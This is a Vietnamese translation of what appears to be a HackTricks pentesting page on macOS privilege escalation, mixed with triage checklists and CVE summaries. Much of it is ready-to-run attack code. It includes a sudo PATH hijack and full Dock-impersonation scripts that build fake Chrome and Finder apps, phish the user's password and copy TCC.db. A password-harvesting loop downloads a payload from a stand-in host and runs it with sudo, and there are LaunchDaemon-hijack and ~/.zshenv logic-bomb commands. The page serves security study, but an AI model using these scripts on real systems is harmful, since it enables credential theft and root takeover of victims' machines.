# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>Leo thang đặc quyền trên macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>Leo thang đặc quyền TCC

Nếu bạn tìm cách leo thang đặc quyền TCC, hãy truy cập:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Leo thang đặc quyền trên Linux

Nhiều kỹ thuật leo thang đặc quyền ảnh hưởng đến Linux hoặc các hệ thống giống Unix khác cũng áp dụng được cho macOS. Xem:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Tương tác với người dùng

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Chiếm quyền sudo

Bạn có thể tìm thấy [kỹ thuật Chiếm quyền sudo ban đầu trong bài viết Leo thang đặc quyền trên Linux](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

Tuy nhiên, macOS **giữ nguyên** **`PATH`** của người dùng khi họ thực thi **`sudo`**. Điều này có nghĩa là một cách khác để thực hiện cuộc tấn công này là **chiếm quyền các tệp nhị phân khác** mà nạn nhân vẫn thực thi khi **chạy sudo:**

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Lưu ý rằng người dùng thiết bị đầu cuối rất có thể đã **cài đặt Homebrew**. Vì vậy, có thể chiếm quyền các tệp nhị phân trong **`/opt/homebrew/bin`**.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Giả mạo Dock

Bằng một chút **thao túng tâm lý** , bạn có thể **mạo danh, chẳng hạn như Google Chrome** trong Dock và thực thi tập lệnh của riêng mình:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Một số gợi ý:

- Kiểm tra xem Dock có Chrome hay không; nếu có, hãy **xóa** mục đó rồi **thêm** **mục Chrome giả** vào **cùng vị trí trong mảng Dock** .

<details>
<summary>Tập lệnh giả mạo Chrome trong Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Một số gợi ý:

- Bạn **không thể xóa Finder khỏi Dock**, vì vậy nếu định thêm Finder vào Dock, bạn có thể đặt Finder giả ngay cạnh Finder thật. Để làm vậy, bạn cần **thêm mục Finder giả vào đầu mảng Dock**.
- Một lựa chọn khác là không đặt nó trong Dock mà chỉ mở nó lên; “Finder yêu cầu điều khiển Finder” cũng không quá kỳ lạ.
- Một cách khác để **leo thang lên quyền root mà không cần hỏi** mật khẩu bằng một hộp thoại đáng sợ là khiến Finder thực sự yêu cầu mật khẩu để thực hiện một hành động cần quyền cao:
  - Yêu cầu Finder sao chép một tệp **`/etc/pam.d`** mới có tên **`sudo`** (Lời nhắc yêu cầu mật khẩu sẽ cho biết “Finder muốn sao chép sudo”)
  - Yêu cầu Finder sao chép một **Plugin ủy quyền** mới (Bạn có thể kiểm soát tên tệp để lời nhắc yêu cầu mật khẩu cho biết “Finder muốn sao chép Finder.bundle”)

<details>
<summary>Tập lệnh giả mạo Finder trong Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Lừa lấy mật khẩu trong lời nhắc + tái sử dụng sudo

Phần mềm độc hại thường lợi dụng tương tác của người dùng để **thu thập mật khẩu có thể dùng với sudo** rồi tái sử dụng bằng chương trình. Một quy trình phổ biến:

1. Xác định người dùng đang đăng nhập bằng `whoami`.
2. **Lặp lại lời nhắc nhập mật khẩu** cho đến khi `dscl . -authonly "$user" "$pw"` trả về thành công.
3. Lưu thông tin xác thực vào bộ nhớ đệm (ví dụ: `/tmp/.pass`) và thực hiện các thao tác cần quyền cao bằng `sudo -S` (truyền mật khẩu qua stdin).

Chuỗi lệnh tối giản ví dụ:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

Sau đó, mật khẩu bị đánh cắp có thể được tái sử dụng để **xóa trạng thái cách ly Gatekeeper bằng `xattr -c`**, sao chép LaunchDaemon hoặc các tệp khác cần quyền cao, và chạy thêm các giai đoạn mà không cần tương tác.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Xác thực mật khẩu thu thập được thông qua PAM

Một hộp thoại yêu cầu nhập văn bản bảo mật trông như thành phần gốc có thể thu thập mật khẩu tài khoản cần kiểm tra và xác thực ngay trong tiến trình thông qua PAM, thay vì khởi chạy `dscl`, `security` hoặc `osascript`. Tiến trình gọi bắt đầu một giao dịch PAM bằng `pam_start`, cung cấp mật khẩu cần kiểm tra thông qua hàm callback trao đổi, gọi `pam_authenticate`, rồi kết thúc giao dịch bằng `pam_end`. Nếu kiểm tra thất bại, có thể quay lại trường mật khẩu; nếu thành công, mật khẩu được xác nhận mà không cần khởi chạy một tiến trình xác minh riêng. Chỉ xác thực PAM **không** nâng quyền cho tiến trình gọi hoặc cấp phép thực hiện các thao tác cần quyền cao.<sup>[[9]](#references)[[10]](#references)</sup>

Nếu mật khẩu đăng nhập và mật khẩu Keychain trùng nhau, mật khẩu đã thu thập cũng có thể dùng được cho các thao tác yêu cầu mật khẩu Keychain hiện tại; xem [các ràng buộc về ACL và danh sách phân vùng của Keychain](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Các vector đặc thù macOS mới hơn (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>`AuthorizationExecuteWithPrivileges` đã lỗi thời nhưng vẫn dùng được

`AuthorizationExecuteWithPrivileges` đã bị đánh dấu lỗi thời từ phiên bản 10.7 nhưng **vẫn hoạt động trên Sonoma/Sequoia**. Nhiều trình cập nhật thương mại gọi `/usr/libexec/security_authtrampoline` với một đường dẫn không đáng tin cậy. Nếu tệp nhị phân đích cho phép người dùng ghi, bạn có thể cài mã độc trá hình và lợi dụng lời nhắc hợp lệ:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

Kết hợp với **các thủ thuật giả mạo ở trên** để hiển thị hộp thoại nhập mật khẩu đáng tin.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Phân loại helper đặc quyền / XPC

Nhiều lỗ hổng leo thang đặc quyền trên macOS của bên thứ ba hiện đại có cùng một dạng: một **LaunchDaemon chạy bằng root** cung cấp **dịch vụ Mach/XPC** từ **`/Library/PrivilegedHelperTools`**, rồi helper hoặc **không xác thực máy khách**, xác thực **quá muộn** (tranh chấp PID), hoặc cung cấp một **phương thức chạy bằng root** sử dụng **đường dẫn/tập lệnh do người dùng kiểm soát**. Đây là dạng lỗi đứng sau nhiều lỗi helper gần đây trong các ứng dụng VPN, trình khởi chạy trò chơi và trình cập nhật.<sup>[[2]](#references)</sup>

Danh sách kiểm tra phân tích nhanh:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Đặc biệt chú ý đến các helper:

- vẫn chấp nhận yêu cầu **sau khi gỡ cài đặt** vì tác vụ vẫn được tải trong `launchd`
- thực thi tập lệnh hoặc đọc cấu hình từ **`/Applications/...`** hay các đường dẫn khác mà người dùng không có quyền root có thể ghi
- dựa vào xác thực ngang hàng **dựa trên PID** hoặc **chỉ dựa trên bundle ID** , vốn có thể bị khai thác do tranh chấp

Để biết thêm chi tiết về các lỗi trong cơ chế ủy quyền của helper, hãy xem [trang này](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md).

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Đường dẫn hệ thống tệp được truyền vào shell chạy với quyền root

Một tác nhân giám sát tệp có đặc quyền có thể biến việc tạo tệp thông thường thành thực thi mã nếu định dạng đường dẫn `srcFile` hoặc `trgfile` của sự kiện thành một lệnh rồi chạy lệnh đó bằng `NSTask` dưới dạng `/bin/bash -c`. Trong các phiên bản tác nhân Proofpoint ITM cho macOS được báo cáo là 4.4.3.148–5.0.1, dịch vụ FAM chạy quyền root đã làm điều này khi OneDrive Known Folder Move (KFM) báo có thay đổi trong thư mục `~/Documents` hoặc `~/Desktop` được quản lý. Đặt đường dẫn trong dấu ngoặc kép **không** bảo vệ được nó: Bash vẫn đánh giá `$(...)` và dấu huyền bên trong dấu ngoặc kép.<sup>[[11]](#references)</sup>

Để thử nghiệm được cấp phép, hãy xác nhận FAM chạy với quyền root và nhận sự kiện từ một thư mục do OneDrive KFM quản lý. Tên tệp được kiểm soát phải chứa nguyên văn cú pháp shell, không thực thi cú pháp đó trong shell tạo tệp. Tên tệp không thể chứa `/`, vì vậy không thể dùng một phép thay thế có chứa đường dẫn làm tên tệp đơn lẻ. Hãy xác minh danh tính hiệu lực của dịch vụ thay vì suy luận từ quyền sở hữu của tệp dấu mốc.<sup>[[11]](#references)</sup>

**Phép thăm dò tên tệp không hoạt động:** Ví dụ bên dưới không tạo được tệp mong muốn. `/` trong phép thay thế nguyên văn được xem là dấu phân cách đường dẫn, không phải một phần của tên tệp, vì vậy thao tác đọc cuối cùng không thể xác nhận việc thực thi với quyền root.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

Lỗi tương tự khi chuyển đường dẫn thành lệnh shell cũng xảy ra trong quá trình kiểm tra nhãn Microsoft Information Protection (MIP) trên các tệp `.docx`, `.xlsx` và `.pptx`: `OITMIPLabels.initWithFile:` tạo lệnh shell cho `/usr/bin/file`, trong khi `getXMLFromDoc:` tạo lệnh cho `unzip -p` và `docProps/custom.xml`. Đây là **một cách kích hoạt khác của cùng lỗ hổng chèn lệnh**, không phải một cơ chế khai thác riêng; hãy xác nhận tính năng xử lý nhãn thực sự xử lý tệp được kiểm soát trước khi thử nghiệm.<sup>[[11]](#references)</sup>

Để rà soát nhị phân, hãy kiểm tra các vị trí gọi `NSTask setLaunchPath:` trong tác nhân Mach-O ARM64, lần theo các chỗ sử dụng chuỗi `/bin/bash` và truy vết các đối số `NSString stringWithFormat:` về các đường dẫn sự kiện hệ thống tệp hoặc tài liệu. Dùng `fs_usage` để đối chiếu thời điểm tạo tệp, chuyển giao FileProvider và xử lý của dịch vụ. Các phương thức được báo cáo có chung cách khởi chạy shell; xem [kiểm tra ứng dụng macOS](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage) để biết các kiến thức cơ bản về truy vết.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>Kế thừa môi trường tập lệnh PackageKit (CVE-2024-27822)

Cho đến khi Apple khắc phục lỗi này trong **Sonoma 14.5**, **Ventura 13.6.7** và **Monterey 12.7.5**, các lượt cài đặt do người dùng khởi chạy thông qua **`Installer.app`** / **`PackageKit.framework`** có thể thực thi **tập lệnh PKG với quyền root trong môi trường của người dùng hiện tại**. Điều đó có nghĩa là một gói sử dụng **`#!/bin/zsh`** sẽ tải **`~/.zshenv`** của kẻ tấn công và chạy tệp đó với quyền **root** khi nạn nhân cài đặt gói.<sup>[[3]](#references)</sup>

Điều này đặc biệt đáng chú ý như một **bom logic**: bạn chỉ cần có chỗ đứng trong tài khoản người dùng và quyền ghi vào tệp khởi động shell, sau đó chờ người dùng chạy một trình cài đặt **dựa trên zsh** dễ bị tổn thương bất kỳ. Điều này thường **không** áp dụng cho các bản triển khai **MDM/Munki** vì chúng chạy trong môi trường của người dùng root.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

Nếu muốn tìm hiểu sâu hơn về việc lạm dụng các trình cài đặt cụ thể, hãy xem thêm [trang này](macos-files-folders-and-binaries/macos-installers-abuse.md).

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>Xung đột đích cài đặt thông qua `.localized`

Một số trình cài đặt bên thứ ba đăng ký một LaunchDaemon chạy với quyền root, có tệp thực thi được tham chiếu bằng một đường dẫn cố định bên trong `/Applications/Target.app`. Nếu kẻ tấn công có thể tạo bundle đó trước với **mã định danh bundle khác**, Installer có thể giữ lại bundle mồi và đặt ứng dụng thật tại `/Applications/Target.localized/Target.app`. Daemon vẫn trỏ đến đường dẫn ban đầu. Do đó, một tệp thực thi do kẻ tấn công kiểm soát bên trong bundle mồi có thể về sau chạy với quyền root.<sup>[[8]](#references)</sup>

Các điều kiện tiên quyết quan trọng là:<sup>[[8]](#references)</sup>

1. Kẻ tấn công có thể tạo hoặc kiểm soát đường dẫn ứng dụng dự kiến.
2. Gói không xóa bundle xung đột.
3. Tác vụ đặc quyền sử dụng đường dẫn được mã hóa cứng bên trong bundle đó.
4. Người dùng hoặc quy trình MDM cài đặt gói và đăng ký tác vụ.

Tìm các bundle đã bị di chuyển, sau đó xem lại các đích LaunchDaemon bằng vòng lặp liệt kê ở phần tiếp theo:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

Một trình cài đặt an toàn hơn sẽ xác định vị trí cuối cùng của bundle và giữ các tệp thực thi đặc quyền ở một vị trí do root sở hữu, chẳng hạn như `/Library/PrivilegedHelperTools`. Trình cài đặt cũng nên xác minh quyền sở hữu và chữ ký mã trước khi đăng ký hoặc khởi chạy tác vụ.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Chiếm quyền đích LaunchDaemon có thể ghi

Tệp plist của LaunchDaemon có thể do root sở hữu, trong khi mục `Program` hoặc mục đầu tiên của `ProgramArguments` lại trỏ vào một thư mục mà người dùng có quyền ghi. Kiểm tra **toàn bộ đường dẫn**, không chỉ quyền thực thi của tệp. Nếu thư mục cha có thể ghi, kẻ tấn công có thể đổi tên một tệp thực thi do root sở hữu và tạo tệp thay thế tại cùng đường dẫn. Tệp thay thế sẽ chạy với quyền root vào lần tiếp theo tác vụ khởi chạy. Khởi động lại máy hoặc khởi động lại dịch vụ thông thường là đủ. Kẻ tấn công không cần quyền để chạy `launchctl bootstrap` trong miền hệ thống.<sup>[[7]](#references)</sup>

Trước tiên, liệt kê từng mục tiêu và thư mục cha trực tiếp của nó:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Khi tệp hoặc thư mục cha có thể ghi, hãy giữ lại tệp nhị phân gốc và thay đường dẫn bằng một tải trọng có thể thực thi. Sau đó chờ daemon đã được tải khởi động lại.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>Cuộc đua con trỏ thông tin xác thực SMR trong XNU (CVE-2025-24118)

Đường dẫn dễ bị tấn công `kauth_cred_proc_update` đã cập nhật `proc_ro.p_ucred` bằng API không nguyên tử `zalloc_ro_mut` trong khi các trình đọc SMR tải con trỏ mà không khóa. Cách kích hoạt công khai sử dụng một tệp nhị phân setgid được chuẩn bị đặc biệt. Một luồng chuyển đổi giữa ID nhóm thực và hiệu dụng của nó, trong khi một luồng khác liên tục gọi một syscall như `getgid()`.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Hãy xem đây là một **nguyên thủy tạo cuộc đua**, không phải một khai thác root có thể dùng ngay. PoC đã công bố chứng minh con trỏ thông tin xác thực bị xé rách. Kết quả thường là kernel bị panic. Nhà nghiên cứu chỉ tái hiện được lỗi hỏng dữ liệu trên Intel và không đưa ra cách kiểm soát xác định đối tượng thông tin xác thực được tạo ra. Apple đã chuyển sang cập nhật bằng thao tác hoán đổi con trỏ nguyên tử trong macOS 15.3.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Vượt qua SIP qua Migration Assistant ("Migraine", CVE-2023-32369)

Ngay cả khi đã có quyền root, SIP vẫn chặn việc ghi vào các vị trí hệ thống. Lỗi **Migraine** lợi dụng entitlement của Migration Assistant `com.apple.rootless.install.heritable` để tạo một tiến trình con kế thừa khả năng vượt qua SIP và ghi đè các đường dẫn được bảo vệ (ví dụ: `/System/Library/LaunchDaemons`).<sup>[[5]](#references)</sup> Chuỗi khai thác:

1. Có được quyền root trên hệ thống đang hoạt động.
2. Kích hoạt `systemmigrationd` bằng trạng thái được tạo thủ công để chạy một tệp nhị phân do kẻ tấn công kiểm soát.
3. Dùng entitlement được kế thừa để vá các tệp được SIP bảo vệ; thay đổi vẫn tồn tại sau khi khởi động lại.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>Đánh tráo biểu thức NSPredicate/XPC (nhóm lỗi CVE-2023-23530/23531)

Nhiều daemon của Apple chấp nhận đối tượng **NSPredicate** qua XPC và chỉ xác thực trường `expressionType`, vốn do kẻ tấn công kiểm soát. Bằng cách tạo một predicate đánh giá các selector tùy ý, bạn có thể đạt được **khả năng thực thi mã trong các dịch vụ XPC chạy với quyền root/hệ thống** (ví dụ: `coreduetd`, `contextstored`). Khi kết hợp với việc thoát khỏi sandbox ứng dụng ban đầu, điều này cho phép **nâng quyền mà không cần lời nhắc người dùng**. Hãy tìm các điểm cuối XPC giải tuần tự hóa predicate nhưng không có visitor vững chắc.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC - Nâng quyền root

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - Vượt qua TCC và nâng quyền bằng mount_apfs

**Bất kỳ người dùng nào** (kể cả người dùng không có đặc quyền) đều có thể tạo và gắn kết một ảnh chụp nhanh Time Machine bằng `-o noowners` và **truy cập TẤT CẢ các tệp** trong ảnh chụp nhanh đó, bỏ qua các bước kiểm tra quyền sở hữu trên ổ đĩa đang hoạt động. Đặc quyền duy nhất cần có là ứng dụng được sử dụng (chẳng hạn như `Terminal`) phải có **Quyền truy cập toàn bộ ổ đĩa** (`kTCCServiceSystemPolicyAllfiles`).

Các lệnh và phần giải thích đầy đủ nằm trên trang về các cách vượt qua TCC:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Thông tin nhạy cảm

Điều này có thể hữu ích để leo thang đặc quyền:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Pentest Partners - năm 2025, năm của mã độc đánh cắp thông tin](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: Leo thang đặc quyền cục bộ trong AWS Client VPN cho macOS](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: Leo thang đặc quyền trong PackageKit của macOS](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Vượt qua SIP của Microsoft “Migraine” (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trung tâm Nghiên cứu Nâng cao Trellix - Một loại lỗi leo thang đặc quyền mới trên macOS và iOS (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [Chiếm quyền LaunchDaemon: leo thang đặc quyền và duy trì hiện diện thông qua quyền thư mục không an toàn](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [LPE trên macOS thông qua thư mục .localized](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs - PamStealer: mã độc macOS giả dạng ứng dụng quản lý bảng tạm](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist - MacSync được soi xét kỹ lưỡng](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - Chèn lệnh root macOS qua FAM trong Proofpoint ITM](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
